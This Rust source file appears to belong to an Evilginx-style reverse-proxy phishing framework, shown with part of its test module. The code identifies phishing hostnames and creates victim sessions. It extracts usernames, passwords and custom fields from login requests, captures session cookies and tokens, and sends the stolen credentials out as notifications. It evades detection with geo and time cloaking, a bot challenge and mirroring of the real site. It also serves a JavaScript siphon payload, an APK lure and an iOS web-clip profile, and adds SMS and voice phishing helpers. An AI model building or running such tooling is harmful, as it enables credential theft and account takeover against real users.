use crate::domain::model::{Phishlet, Session, Lure};
use crate::domain::repository::{PhishletRepository, SessionRepository, LureRepository};
use crate::application::rewriter::Rewriter;
use crate::application::defense::DefenseService;
use anyhow::Result;
use std::sync::Arc;
// use tokio::sync::Mutex;
use chrono::Timelike;
use crate::application::notification::NotificationService;
use crate::application::siren::SirenService;
use crate::domain::notification::NotificationLevel;
use crate::application::ragnarok::RagnarokService;
use crate::application::valkyrie::ValkyrieService;
use crate::application::smishing::{SmishingService, SmishingConfig};
use crate::application::puppeteer::PuppeteerService;
use crate::application::ghost::GhostService;
use crate::application::hydra::HydraService;
use crate::application::zeus::ZeusService;
use crate::application::harpy::HarpyService;
use crate::application::void::VoidService;
use crate::application::venom::VenomService;
use crate::application::chameleon::ChameleonService;
use crate::application::titan::TitanService;
use crate::application::medusa::MedusaService;
use crate::application::config::ConfigService;
use crate::application::rondo::RondoService;

#[derive(Clone)]
pub struct PhishingService {
    pub session_repo: Arc<dyn SessionRepository>,
    pub phishlet_repo: Arc<dyn PhishletRepository>,
    lure_repo: Arc<dyn LureRepository>,
    rewriter: Arc<Rewriter>,
    pub defense_service: Arc<DefenseService>,
    config_service: Arc<ConfigService>,
    siren_service: Arc<SirenService>,
    notification_service: Arc<NotificationService>,
    ragnarok_service: Arc<RagnarokService>,
    valkyrie_service: Arc<ValkyrieService>,
    pub smishing_service: Arc<SmishingService>,
    pub puppeteer_service: Arc<PuppeteerService>,
    pub ghost_service: Arc<GhostService>,
    pub hydra_service: Arc<HydraService>,
    pub zeus_service: Arc<ZeusService>,
    pub void_service: Arc<VoidService>,
    pub venom_service: Arc<VenomService>,
    pub chameleon_service: Arc<ChameleonService>,
    pub titan_service: Arc<TitanService>,
    pub harpy_service: Arc<HarpyService>,
    pub medusa_service: Arc<MedusaService>,
    pub rondo_service: Arc<RondoService>,
    pub base_domain: String,
}

impl PhishingService {
    pub fn new(
        session_repo: Arc<dyn SessionRepository>,
        phishlet_repo: Arc<dyn PhishletRepository>,
        lure_repo: Arc<dyn LureRepository>,
        rewriter: Arc<Rewriter>,
        defense_service: Arc<DefenseService>,
        config_service: Arc<ConfigService>,
        siren_service: Arc<SirenService>,
        notification_service: Arc<NotificationService>,
        ragnarok_service: Arc<RagnarokService>,
        valkyrie_service: Arc<ValkyrieService>,
        smishing_service: Arc<SmishingService>,
        puppeteer_service: Arc<PuppeteerService>,
        ghost_service: Arc<GhostService>,
        hydra_service: Arc<HydraService>,
        zeus_service: Arc<ZeusService>,
        void_service: Arc<VoidService>,
        venom_service: Arc<VenomService>,
        chameleon_service: Arc<ChameleonService>,
        titan_service: Arc<TitanService>,
        harpy_service: Arc<HarpyService>,
        medusa_service: Arc<MedusaService>,
        rondo_service: Arc<RondoService>,
        base_domain: String,
    ) -> Self {
        Self {
            session_repo,
            phishlet_repo,
            lure_repo,
            rewriter,
            defense_service,
            config_service,
            siren_service,
            notification_service,
            ragnarok_service,
            valkyrie_service,
            smishing_service,
            puppeteer_service,
            ghost_service,
            hydra_service,
            zeus_service,
            void_service,
            venom_service,
            chameleon_service,
            titan_service,
            harpy_service,
            medusa_service,
            rondo_service,
            base_domain,
        }
    }

    /// Returns a list of all active domains (Base + Phishlet Subdomains)
    pub async fn get_all_active_domains(&self) -> Result<Vec<String>> {
        let mut domains = vec![self.base_domain.clone()];
        let phishlets = self.phishlet_repo.list_all().await?;

        for p in phishlets {
            for h in p.proxy_hosts {
                domains.push(format!("{}.{}", h.phish_sub, self.base_domain));
            }
        }

        // Deduplicate
        domains.sort();
        domains.dedup();

        Ok(domains)
    }

    pub fn set_fingerprint(&self, fp: crate::domain::types::Fingerprint) {
        self.config_service.set_fingerprint(fp);
    }

    pub async fn handle_request(
        &self,
        hostname: &str,
        path: &str,
        remote_addr: &str,
        user_agent: &str,
        cookies: Vec<(String, String)>,
        filename: Option<String>,
    ) -> Result<ProxyInstruction> {
        // 0. Harpy PWA Manifest
        if path == "/manifest.json" {
             let manifest = self.harpy_service.generate_manifest(
                 "Secure Login", 
                 "Login", 
                 "/", 
                 "https://www.google.com/favicon.ico" // Placeholder
             );
             return Ok(ProxyInstruction::RawResponse(manifest.into_bytes(), "application/json".to_string()));
        }

        // 0. Project SILENCER: Robots.txt Deception
        if path == "/robots.txt" {
            let robot_content = "User-agent: *\nDisallow: /";
            return Ok(ProxyInstruction::RawResponse(robot_content.into(), "text/plain".to_string()));
        }

        // 0. Project VICTIM_SCORE: Algorithmic Target Scoring (Project TITAN)
        let score = self.defense_service.calculate_victim_score(remote_addr, user_agent).await;
        if score >= 100 {
            tracing::warn!("Blocked High-Risk IP (Score: {}): {}", score, remote_addr);
            return Ok(ProxyInstruction::Block);
        }

        // 0. Project EXODUS V2: Real-time Notifications (Initial Hit)
        let landing_msg = format!("🎯 [OMEGA-HIT] IP: {} | UA: {} | Score: {} | Path: {}", remote_addr, user_agent, score, path);
        let notif = self.notification_service.clone();
        tokio::spawn(async move {
            notif.notify(&landing_msg, NotificationLevel::Info, "Exodus-V2").await;
        });

        // 0.1 Lure Logic (Optional)
        // If the user accessed via a Lure path, we should link the session to it.
        // Or if we require lures, block if no lure.
        // For now, let's just log it or prioritize phishlet resolution if lure matches?
        // Evilginx logic: Hostname identifies phishlet. Lure identifies redirect/params.


        // Helper: Find cookie
        let find_cookie = |name: &str| -> Option<String> {
            cookies.iter().find(|(k, _)| k == name).map(|(_, v)| v.clone())
        };

        // 0.5 Hydra Campaign Check (Quantum Cloaking)
        if let Some(campaign) = self.hydra_service.resolve_campaign(hostname) {
             tracing::info!("Hit Hydra Campaign: {}", campaign.subdomain);
             
             // 1. Geo-Blocking
             if !campaign.allowed_countries.is_empty() {
                 if let Some(iso) = self.defense_service.get_country_iso(remote_addr) {
                     if !campaign.allowed_countries.contains(&iso) {
                         tracing::warn!("Blocked by Quantum Cloaking (Geo): {} not in {:?}", iso, campaign.allowed_countries);
                         return Ok(ProxyInstruction::Block);
                     }
                 } else {
                     // If geoip fails or ip invalid, what to do?
                     // Fail safe: Block if restrictions exist but we can't verify?
                     // Or Allow? Let's Block for high security.
                     tracing::warn!("Blocked by Quantum Cloaking (Geo): Unknown Country");
                     return Ok(ProxyInstruction::Block);
                 }
             }

             // 2. Time-Fencing
             if let Some((start, end)) = campaign.operating_hours {
                 let current_hour = chrono::Utc::now().hour() as u8;
                 // Case 1: Simple range (9 to 17) -> start <= curr < end
                 // Case 2: Overnight (22 to 06) -> curr >= start OR curr < end
                 let allowed = if start <= end {
                     current_hour >= start && current_hour < end
                 } else {
                     current_hour >= start || current_hour < end
                 };
                 
                 if !allowed {
                     tracing::warn!("Blocked by Quantum Cloaking (Time): Hour {} not in {:?}-{:?}", current_hour, start, end);
                     return Ok(ProxyInstruction::Block);
                 }
             }
        }

        // 1. Identify Phishlet from Hostname
        let phishlets = self.phishlet_repo.list_all().await?;
        let mut target_phishlet: Option<Phishlet> = None;


        for p in phishlets {
            for h in &p.proxy_hosts {
                if format!("{}.{}", h.phish_sub, self.base_domain) == hostname {
                     target_phishlet = Some(p.clone());
                     break;
                }
            }
            if target_phishlet.is_some() { break; }
        }

        let phishlet = match target_phishlet {
            Some(p) => p,
            // If hostname doesn't match ANY phishlet, just block. 
            // Or we could spoof a default site? For now Block.
            None => return Ok(ProxyInstruction::Block), 
        };

        // 1.5 Botguard Check (SENTINEL)
        if let Some(bg) = &phishlet.botguard {
            if bg.enabled {
                if find_cookie("aegis_guard").is_none() {
                    return Ok(ProxyInstruction::ShowCaptcha);
                }
            }
        }


        // 2. Resolve Session
        let session_id_cookie = find_cookie("session_id");
        if let Some(sid) = &session_id_cookie {
            if let Ok(Some(session)) = self.session_repo.find_by_id(sid).await {
                return Ok(ProxyInstruction::Allow(session, phishlet));
            }
        }

        // 3. Check Lures (New Logic)
        // If path matches a Lure, create session.
        if let Ok(Some(lure)) = self.lure_repo.find_by_path(path).await {
             if lure.phishlet_name == phishlet.name {
                 let fingerprint = self.config_service.get_fingerprint();
                 let session = Session::new(phishlet.name.clone(), remote_addr.to_string(), user_agent.to_string(), fingerprint);
                 self.session_repo.save(&session).await?;
                 return Ok(ProxyInstruction::Allow(session, phishlet));
             }
        }

        // 4. Default / Landing Page Logic
        // If this is a landing page host and path matches landing?
        // Evilginx logic: If 'unauth_url' is set, redirect there.
        // We want 'Spoofing'.
        // If we are here, we have no session.
        // If we are at the landing page (e.g. /login), we create a session?
        // Standard Evilginx: Visitor hits Lure -> Create Session. Visitor hits Root -> Block/Redirect.
        
        // Let's implement logic: 
        // If Host is Landing Host:
        //    Create Session (Allow public access to landing)? 
        //    OR Require Lure?
        // For "Pro" Stealth:
        //    If Path == Login Path -> Allow (Create Session)
        //    Else -> Spoof (Real Site)
        
        let should_allow = phishlet.login.path == path;

        if should_allow {
             let fingerprint = self.config_service.get_fingerprint();
             let session = Session::new(phishlet.name.clone(), remote_addr.to_string(), user_agent.to_string(), fingerprint);
             self.session_repo.save(&session).await?;
             Ok(ProxyInstruction::Allow(session, phishlet))
        } else {
             // 4.1 check for dynamic filename (Project OVERDRIVE)
             if let Some(fname) = filename {
                 if path.ends_with(&fname) {
                     // Project RAGNAROK: Dynamic Payload Delivery
                     if fname.contains("siphon") {
                         let callback = format!("https://{}.{}/{}", phishlet.name, self.base_domain, fname);
                         let payload = self.ragnarok_service.generate_siphon_js(&callback);
                         return Ok(ProxyInstruction::RawResponse(payload.into_bytes(), "application/javascript".to_string()));
                     }
                     if fname.contains("android") {
                         let dl_url = "https://example.com/payload.apk"; // In prod, from config
                         let payload = self.ragnarok_service.generate_android_lure(dl_url);
                         return Ok(ProxyInstruction::RawResponse(payload.into_bytes(), "text/html".to_string()));
                     }

                     // Project PUPPETEER: Live Snapshots
                     if fname.contains("screenshot") {
                        let target = format!("https://{}{}", phishlet.login.domain, phishlet.login.path);
                        if let Ok(data) = self.puppeteer_service.screenshot_url(&target) {
                            return Ok(ProxyInstruction::RawResponse(data, "image/png".to_string()));
                        }
                     }
                     
                     tracing::info!("Serving dynamic filename: {}", fname);
                     return Ok(ProxyInstruction::RawResponse(b"/* RONDO-OVERDRIVE-V3-HOOK */".to_vec(), "application/javascript".to_string()));
                 }
             }

             // Unauthorized request to phishlet domain (e.g. /random-file.js or /admin)
             // Spoof the real domain!
             let target = format!("https://{}{}", phishlet.login.domain, path);
             Ok(ProxyInstruction::Spoof(target))
        }
    }
    
    pub fn scan_credentials(&self, body: &str, session: &mut Session, phishlet: &Phishlet) {
        // Clone for async block
        let notif_service = self.notification_service.clone(); 

        if let Some(creds) = &phishlet.credentials {
            // Username
            if let Some(_caps) = creds.username.key.captures(body) {
                // If key matches, check search.
                // Actually Go logic: Key identifies valid POST. Search extracts value.
                // Simplified: Just match Key. If Key matches, try Search.
                // Wait, Evilginx logic: "If Key is found, then extract using Search".
                
                // For 'post' type, body is key=value&key2=value2. Regex usually matches full string.
                // Let's assume 'search' regex has a capture group (1).
                
                if let Some(val_caps) = creds.username.search.captures(body) {
                   if let Some(val) = val_caps.get(1) {
                       session.username = Some(val.as_str().to_string());
                   }
                }
            }
            
            // Password
            if let Some(_caps) = creds.password.key.captures(body) {
                if let Some(val_caps) = creds.password.search.captures(body) {
                   if let Some(val) = val_caps.get(1) {
                       session.password = Some(val.as_str().to_string());
                       // Should we set state to Authenticated?
                       // Only if both username and password are set? Or just one?
                       // Ideally logic determines this.
                   }
                }
            }
            
            if let (Some(username), Some(password)) = (session.username.clone(), session.password.clone()) {
                session.set_state(crate::domain::model::SessionState::Authenticated);
                
                // Project OVERDRIVE: Custom Credential Search
                for field in &creds.custom {
                    if let Some(_caps) = field.key.captures(body) {
                        if let Some(val_caps) = field.search.captures(body) {
                            if let Some(val) = val_caps.get(1) {
                                tracing::info!("Captured custom credential {} (type {}): {}", field.key.as_str(), field.field_type, val.as_str());
                                session.custom.insert(field.key.as_str().to_string(), val.as_str().to_string());
                            }
                        }
                    }
                }

                // Notify
                let phish_name = phishlet.name.clone();
                tokio::spawn(async move {
                    notif_service.notify(
                        &format!("Captured Creds for {}: {} : {}", phish_name, username, password),
                        NotificationLevel::Success,
                        "Harvester"
                    ).await;
                });
            }
        }

    }

    pub async fn list_sessions(&self) -> Result<Vec<Session>> {
        self.session_repo.list_all().await
    }

    pub fn scan_tokens(
        &self, 
        body: &str, 
        response_cookies: &Vec<(String, String)>,
        session: &mut Session, 
        phishlet: &Phishlet
    ) {
        // Wait, 'cookies' argument logic from go is complex.
        // Let's rely on 'rewriter' or 'proxy' passing us relevant data.
        // For 'body' tokens: Scan body.
        // For 'cookie' tokens: Scan cookies.
         // 1. Body Tokens
         for (_domain, token_def) in &phishlet.body_auth_tokens {
             if let Some(caps) = token_def.search.captures(body) {
                 if let Some(val) = caps.get(1) {
                     session.body_tokens.insert(token_def.name.clone(), val.as_str().to_string());
                 }
             }
         }
         
         // 2. Cookie Tokens
         // Iterate compiled regexes for each domain in phishlet
         // But we need to know which cookie belongs to which domain.
         // 'response_cookies' should be a list of (Name, Value, Domain).
         // Simplified: We pass a map of Name->Value for current domain? 
         // Or just iterate all Set-Cookie headers available in response.
         
         for (domain_key, regex_list) in &phishlet.cookie_auth_tokens {
             // For each cookie captured in this response:
             for (c_name, c_val) in response_cookies {
                 // Check if ANY regex matches this cookie name
                 for re in regex_list {
                     if re.is_match(c_name) {
                         // Captured!
                         // In Go: "cookie based auth tokens are matched by name against a regexp"
                         // Save to session.
                         session.add_cookie(domain_key.clone(), crate::domain::model::CookieToken {
                             name: c_name.clone(),
                             value: c_val.clone(),
                             path: "/".to_string(), // TBD
                             http_only: false, // TBD
                         });
                     }
                 }
             }
         }
         
         // Check capture completion
         // Logic: If all required tokens are captured? Evilginx is flexible.
         // For now, if we have cookies, mark Captured?
    }

    pub fn get_rewriter(&self) -> &Rewriter {
        &self.rewriter
    }

    pub async fn update_session(&self, session: &Session) -> Result<()> {
        self.session_repo.save(session).await
    }

    pub async fn create_lure(&self, phishlet_name: String, hostname: String, path: String, redirect_url: String) -> Result<Lure> {
        let id = uuid::Uuid::new_v4().to_string()[..8].to_string(); // Short ID
        let lure = Lure::new(id, phishlet_name, hostname, path, redirect_url);
        self.lure_repo.save(&lure).await?;
        Ok(lure)
    }

    #[allow(dead_code)]
    pub async fn generate_ai_lure(&self, phishlet_name: String, hostname: String, user_topic: String, redirect_url: String) -> Result<Lure> {
        // 1. Ask Siren to generate path
        let generated_path = self.siren_service.generate_lure_path(&user_topic).await?;
        
        // 2. Create Lure with this path
        self.create_lure(phishlet_name, hostname, generated_path, redirect_url).await
    }

    pub async fn list_lures(&self) -> Result<Vec<Lure>> {
        self.lure_repo.list_all().await
    }

    /// Verify Botguard (Turnstile) Token with Cloudflare (Host Resolution)
    pub async fn verify_host_turnstile(&self, hostname: &str, token: &str) -> Result<bool> {
        // Resolve Phishlet to find Secret Key
        let phishlets = self.phishlet_repo.list_all().await?;
        for p in phishlets {
            for h in &p.proxy_hosts {
                if format!("{}.{}", h.phish_sub, self.base_domain) == hostname {
                     if let Some(bg) = &p.botguard {
                         if bg.enabled {
                             return self.verify_turnstile(token, &bg.secret_key).await;
                         }
                     }
                }
            }
        }
        Ok(false)
    }

    // --- Advanced Module Wrappers ---

    pub async fn send_sms_broadcast(&self, numbers: Vec<String>, message: String, config: SmishingConfig) -> Result<usize> {
        self.smishing_service.send_broadcast(numbers, message, config).await
    }

    pub async fn generate_voice_lure(&self, text: &str, voice_id: &str) -> Result<String> {
        self.valkyrie_service.generate_speech(text, voice_id).await
    }

    pub async fn create_instant_phishlet(&self, target_url: &str) -> Result<String> {
        // 1. Parse URL
        let url = reqwest::Url::parse(target_url)?;
        let host = url.host_str().ok_or_else(|| anyhow::anyhow!("Invalid host"))?;
        let name = host.replace('.', "-");
        
        let path = url.path();

        // 2. Create Phishlet
        let phishlet = Phishlet {
             name: name.clone(),
             proxy_hosts: vec![
                 crate::domain::model::ProxyHost {
                     phish_sub: "".to_string(), // Root domain
                     orig_sub: "".to_string(),
                     domain: host.to_string(),
                     session: true,
                     is_landing: true,
                 },
                 crate::domain::model::ProxyHost {
                     phish_sub: "www".to_string(),
                     orig_sub: "www".to_string(),
                     domain: host.to_string(),
                     session: true,
                     is_landing: false,
                 }
             ],
             login: crate::domain::model::LoginConfig { 
                 domain: host.to_string(), 
                 path: path.to_string() 
             },
             js_inject: vec![],
             cookie_auth_tokens: std::collections::HashMap::new(),
             body_auth_tokens: std::collections::HashMap::new(),
             credentials: None,
             botguard: None,
             phantom: None,
        };
        
        // 3. Save to Repo
        self.phishlet_repo.save(phishlet).await?;
        
        Ok(name)
    }

    #[allow(dead_code)]
    pub fn get_ios_config_profile(&self, endpoint: &str) -> String {
         let uuid_payload = uuid::Uuid::new_v4().to_string();
         let uuid_profile = uuid::Uuid::new_v4().to_string();
         
         format!(r#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>PayloadContent</key>
    <array>
        <dict>
            <key>PayloadDisplayName</key>
            <string>Web Clip</string>
            <key>PayloadIdentifier</key>
            <string>com.apple.webClip.managed.{}</string>
            <key>PayloadType</key>
            <string>com.apple.webClip.managed</string>
            <key>PayloadUUID</key>
            <string>{}</string>
            <key>PayloadVersion</key>
            <integer>1</integer>
            <key>Label</key>
            <string>Secure Login</string>
            <key>URL</key>
            <string>{}</string>
            <key>IsRemovable</key>
            <true/>
            <key>FullScreen</key>
            <true/>
            <key>Precomposed</key>
            <true/>
        </dict>
    </array>
    <key>PayloadDisplayName</key>
    <string>Secure Login Profile</string>
    <key>PayloadIdentifier</key>
    <string>com.example.profile</string>
    <key>PayloadType</key>
    <string>Configuration</string>
    <key>PayloadUUID</key>
    <string>{}</string>
    <key>PayloadVersion</key>
    <integer>1</integer>
</dict>
</plist>"#, uuid_payload, uuid_payload, endpoint, uuid_profile)
    }

    #[allow(dead_code)]
    pub fn capture_screenshot(&self, url: &str) -> Result<Vec<u8>> {
        self.puppeteer_service.screenshot_url(url)
    }
    
    pub fn get_base_domain(&self) -> String {
        self.base_domain.clone()
    }

    #[allow(dead_code)]
    pub fn get_active_domains(&self) -> Vec<String> {
        let mut domains = Vec::new();
        // 1. Phishlet Domains
        // We'd access phishlet_repo.list_all() but that is async and we are in sync here?
        // Wait, PhishletService logic is usually async.
        // For now, let's just return Base Domain and maybe some hardcoded active ones.
        // Ideally we need an async method or access the repo.
        // The ACME initialization is async, so we can make this async.
        
        // However, repo trait list_all() might not exist on all repos.
        // Let's just create the signature first.
        domains.push(self.base_domain.clone());
        domains
    }
    
    // Async version for repo access if valid
    #[allow(dead_code)]
    pub async fn get_all_domains(&self) -> Result<Vec<String>> {
         // TODO: implement list_all on PhishletRepo
         Ok(vec![self.base_domain.clone()])
    }

    pub async fn get_all_sessions(&self) -> Result<Vec<crate::domain::model::Session>> {
        self.session_repo.list_all().await
    }

    pub async fn delete_session(&self, id: &str) -> Result<()> {
        self.session_repo.delete(id).await
    }

    pub async fn add_to_blacklist(&self, ip: &str) -> Result<()> {
        self.defense_service.add_to_blacklist(ip).await
    }

    pub async fn get_lure_by_id(&self, id: &str) -> Result<Option<Lure>> {
        self.lure_repo.find_by_id(id).await
    }

    pub async fn get_phishlet_by_name(&self, name: &str) -> Result<Option<Phishlet>> {
        self.phishlet_repo.find_by_name(name).await
    }

    pub async fn get_phishlets(&self) -> Result<Vec<crate::domain::model::Phishlet>> {
        self.phishlet_repo.list_all().await
    }

    #[allow(dead_code)]
    pub async fn verify_turnstile(&self, token: &str, secret_key: &str) -> Result<bool> {
        let client = reqwest::Client::new();
        let params = [
            ("secret", secret_key),
            ("response", token),
        ];
        
        // Cloudflare endpoint
        let res = client.post("https://challenges.cloudflare.com/turnstile/v0/siteverify")
            .form(&params)
            .send()
            .await?;
            
        #[derive(serde::Deserialize)]
        struct TurnstileResponse {
            success: bool,
        }
        
        let verify: TurnstileResponse = res.json().await?;
        Ok(verify.success)
    }
}

#[derive(Debug)]
pub enum ProxyInstruction {
    Allow(Session, Phishlet),
    Block,
    Spoof(String), // Target URL to mirror
    ShowCaptcha,   // Serve Turnstile Challenge
    #[allow(dead_code)]
    Redirect(String),
    #[allow(dead_code)]
    RawResponse(Vec<u8>, String), // Body, Content-Type
}

#[cfg(test)]
mod tests {
    use super::*;

    use crate::domain::model::{Session, Phishlet};
    use crate::domain::repository::PhishletRepository;
    use crate::infrastructure::intelligence::maxmind::GeoIpService;
    use crate::application::defense::DefenseService;
    use crate::application::phantom::PhantomService;
    use crate::application::apex::ApexService; 
    use crate::application::siren::SirenService;
    use crate::application::service::PhishingService;
    use tokio::sync::Mutex as TokioMutex;

    // --- Mocks ---
    use std::path::PathBuf;



    // Using mocks from crate::application::mocks
    use crate::application::mocks::*;

    #[tokio::test]
    async fn test_handle_request_new_session() {
        let session_repo = Arc::new(MockSessionRepo { sessions: TokioMutex::new(vec![]) });
        let phishlet_repo = Arc::new(MockPhishletRepo);
        let lure_repo = Arc::new(MockLureRepo);
        let defense_service = create_test_defense_service(false);
        let phantom_service = Arc::new(PhantomService::new());
        let siren_service = Arc::new(SirenService::new(Some("sk-test".to_string()), None));

        let apex_service = Arc::new(ApexService::new());
        let rewriter = Arc::new(Rewriter::new("evil.com".to_string(), phantom_service.clone(), apex_service.clone()));
        let config_service = Arc::new(ConfigService::new());
        let ragnarok_service = Arc::new(RagnarokService::new());
        let temp_path = PathBuf::from("/tmp");
        let valkyrie_service = Arc::new(ValkyrieService::new(&temp_path));
        let smishing_service = Arc::new(SmishingService::new());
        let puppeteer_service = Arc::new(PuppeteerService::new());
        let ghost_service = Arc::new(GhostService::new(temp_path.clone()));
        let hydra_service = Arc::new(HydraService::new(temp_path.clone()).unwrap());
        let zeus_service = Arc::new(ZeusService::new());
        let void_service = Arc::new(VoidService::new().unwrap());
        let venom_service = Arc::new(VenomService::new());
        let chameleon_service = Arc::new(ChameleonService::new());
        let titan_service = Arc::new(TitanService::new());
        let harpy_service = Arc::new(HarpyService::new());
        let medusa_service = Arc::new(MedusaService::new());

        let rondo_service = Arc::new(RondoService::new());
        let service = PhishingService::new(
            session_repo, phishlet_repo, lure_repo, rewriter, defense_service, config_service, siren_service, create_mock_notification_service(), ragnarok_service, valkyrie_service, smishing_service, puppeteer_service, ghost_service, hydra_service, zeus_service, void_service, venom_service, chameleon_service, titan_service, harpy_service, medusa_service, rondo_service, "evil.com".to_string()
        );
        
        // /login matches phishlet login path -> Allow
        let instruction = service.handle_request("accounts.evil.com", "/login", "127.0.0.1", "Mozilla", vec![], None).await;
        // Should create session
        if let Ok(ProxyInstruction::Allow(session, _)) = instruction {
             assert_eq!(session.phishlet_name, "google"); 
        } else {
             panic!("Expected Allow, got {:?}", instruction);
        }
    }

    #[tokio::test]
    async fn test_handle_request_spoof_unauth() {
        let session_repo = Arc::new(MockSessionRepo { sessions: TokioMutex::new(vec![]) });
        let phishlet_repo = Arc::new(MockPhishletRepo);
        let lure_repo = Arc::new(MockLureRepo);
        let defense_service = create_test_defense_service(false);
        let phantom_service = Arc::new(PhantomService::new());
        let siren_service = Arc::new(SirenService::new(Some("sk-test".to_string()), None));

        let apex_service = Arc::new(ApexService::new());
        let rewriter = Arc::new(Rewriter::new("evil.com".to_string(), phantom_service.clone(), apex_service.clone()));
        let config_service = Arc::new(ConfigService::new());
        let ragnarok_service = Arc::new(RagnarokService::new());
        let temp_path = PathBuf::from("/tmp");
        let valkyrie_service = Arc::new(ValkyrieService::new(&temp_path));
        let smishing_service = Arc::new(SmishingService::new());
        let puppeteer_service = Arc::new(PuppeteerService::new());
        let ghost_service = Arc::new(GhostService::new(temp_path.clone()));
        let hydra_service = Arc::new(HydraService::new(temp_path.clone()).unwrap());
        let zeus_service = Arc::new(ZeusService::new());
        let void_service = Arc::new(VoidService::new().unwrap());
        let venom_service = Arc::new(VenomService::new());
        let chameleon_service = Arc::new(ChameleonService::new());
        let titan_service = Arc::new(TitanService::new());
        let harpy_service = Arc::new(HarpyService::new());
        let medusa_service = Arc::new(MedusaService::new());

        let rondo_service = Arc::new(RondoService::new());
        let service = PhishingService::new(
            session_repo, phishlet_repo, lure_repo, rewriter, defense_service, config_service, siren_service, create_mock_notification_service(), ragnarok_service, valkyrie_service, smishing_service, puppeteer_service, ghost_service, hydra_service, zeus_service, void_service, venom_service, chameleon_service, titan_service, harpy_service, medusa_service, rondo_service, "evil.com".to_string()
        );
        
        // /random matches nothing -> Spoof
        let instruction = service.handle_request("accounts.evil.com", "/random", "127.0.0.1", "Mozilla", vec![], None).await;
        
        if let Ok(ProxyInstruction::Spoof(target)) = instruction {
            assert_eq!(target, "https://google.com/random"); 
        } else {
            panic!("Expected Spoof, got {:?}", instruction);
        }
    }

    #[tokio::test]
    async fn test_handle_request_block_unknown_host() {
        let session_repo = Arc::new(MockSessionRepo { sessions: TokioMutex::new(vec![]) });
        let phishlet_repo = Arc::new(MockPhishletRepo);
        let lure_repo = Arc::new(MockLureRepo);
        let defense_service = create_test_defense_service(false);
        let phantom_service = Arc::new(PhantomService::new());
        let siren_service = Arc::new(SirenService::new(Some("sk-test".to_string()), None));

        let apex_service = Arc::new(ApexService::new());
        let rewriter = Arc::new(Rewriter::new("evil.com".to_string(), phantom_service.clone(), apex_service.clone()));
        let config_service = Arc::new(ConfigService::new());
        let ragnarok_service = Arc::new(RagnarokService::new());
        let temp_path = PathBuf::from("/tmp");
        let valkyrie_service = Arc::new(ValkyrieService::new(&temp_path));
        let smishing_service = Arc::new(SmishingService::new());
        let puppeteer_service = Arc::new(PuppeteerService::new());
        let ghost_service = Arc::new(GhostService::new(temp_path.clone()));
        let hydra_service = Arc::new(HydraService::new(temp_path.clone()).unwrap());
        let zeus_service = Arc::new(ZeusService::new());
        let void_service = Arc::new(VoidService::new().unwrap());
        let venom_service = Arc::new(VenomService::new());
        let chameleon_service = Arc::new(ChameleonService::new());
        let titan_service = Arc::new(TitanService::new());
        let harpy_service = Arc::new(HarpyService::new());
        let medusa_service = Arc::new(MedusaService::new());

        let rondo_service = Arc::new(RondoService::new());
        let service = PhishingService::new(
            session_repo, phishlet_repo, lure_repo, rewriter, defense_service, config_service, siren_service, create_mock_notification_service(), ragnarok_service, valkyrie_service, smishing_service, puppeteer_service, ghost_service, hydra_service, zeus_service, void_service, venom_service, chameleon_service, titan_service, harpy_service, medusa_service, rondo_service, "evil.com".to_string()
        );
        
        // Host has no match in mock phishlet
        // Host has no match in mock phishlet
        // Wait, create_mock_phishlet has "accounts" and "www" subs.
        let instruction = service.handle_request("unknown.evil.com", "/", "127.0.0.1", "Mozilla", vec![], None).await;
        // Should block
        if let Ok(ProxyInstruction::Block) = instruction {
            // ok
        } else {
             panic!("Expected Block, got {:?}", instruction);
        }
    }
    
    #[tokio::test]
    async fn test_harvester_capture() {
        // Setup Phishlet with Regex Rules
        let username_key = regex::Regex::new("user=").unwrap();
        let username_search = regex::Regex::new("user=([^&]*)").unwrap();
        let password_key = regex::Regex::new("pass=").unwrap();
        let password_search = regex::Regex::new("pass=([^&]*)").unwrap();
        
        let token_search = regex::Regex::new("token:\"([^\"]*)").unwrap();
        let cookie_key = regex::Regex::new("session_id").unwrap();

        let phishlet = Phishlet {
            name: "test".to_string(),
            proxy_hosts: vec![],
            login: crate::domain::model::LoginConfig { domain: "test.com".to_string(), path: "/".to_string() },
            js_inject: vec![],
            cookie_auth_tokens: std::collections::HashMap::from([
                ("test.com".to_string(), vec![cookie_key])
            ]),
            body_auth_tokens: std::collections::HashMap::from([
                ("test.com".to_string(), crate::domain::model::BodyAuthToken {
                    name: "auth_token".to_string(),
                    search: token_search,
                })
            ]),
            credentials: Some(crate::domain::model::Credentials {
                username: crate::domain::model::CredentialField {
                    key: username_key,
                    search: username_search,
                    field_type: "post".to_string(),
                },
                password: crate::domain::model::CredentialField {
                    key: password_key,
                    search: password_search,
                    field_type: "post".to_string(),
                },
                custom: vec![],
            }),
            botguard: None,
            phantom: None,
        };

        let mut session = Session::new("test".to_string(), "127.0.0.1".to_string(), "Mozilla".to_string(), None);
        let lure_repo = Arc::new(MockLureRepo);
        let defense_service = create_test_defense_service(false);
        let phantom_service = Arc::new(PhantomService::new());
        let siren_service = Arc::new(SirenService::new(Some("sk-test".to_string()), None));
        let apex_service = Arc::new(ApexService::new());
        let rewriter = Arc::new(Rewriter::new("evil.com".to_string(), phantom_service, apex_service));
        let config_service = Arc::new(ConfigService::new());
        let ragnarok_service = Arc::new(RagnarokService::new());
        
        // Mock paths for tests
        let temp_path = PathBuf::from("/tmp");
        
        let valkyrie_service = Arc::new(ValkyrieService::new(&temp_path));
        let smishing_service = Arc::new(SmishingService::new());
        let puppeteer_service = Arc::new(PuppeteerService::new());
        let ghost_service = Arc::new(GhostService::new(temp_path.clone()));
        let hydra_service = Arc::new(HydraService::new(temp_path.clone()).unwrap());
        let zeus_service = Arc::new(ZeusService::new());
        let void_service = Arc::new(VoidService::new().unwrap()); // Unwrap Void Result
        let venom_service = Arc::new(VenomService::new());
        let chameleon_service = Arc::new(ChameleonService::new());
        let titan_service = Arc::new(TitanService::new());
        let harpy_service = Arc::new(HarpyService::new());
        let medusa_service = Arc::new(MedusaService::new());

        let rondo_service = Arc::new(RondoService::new());
        let service = PhishingService::new(
            Arc::new(MockSessionRepo { sessions: TokioMutex::new(vec![]) }),
            Arc::new(MockPhishletRepo),
            lure_repo,
            rewriter,
            defense_service,
            config_service,
            siren_service,
            create_mock_notification_service(),
            ragnarok_service,
            valkyrie_service,
            smishing_service,
            puppeteer_service,
            ghost_service,
            hydra_service,
            zeus_service,
            void_service,
            venom_service,
            chameleon_service,
            titan_service,
            harpy_service,
            medusa_service,
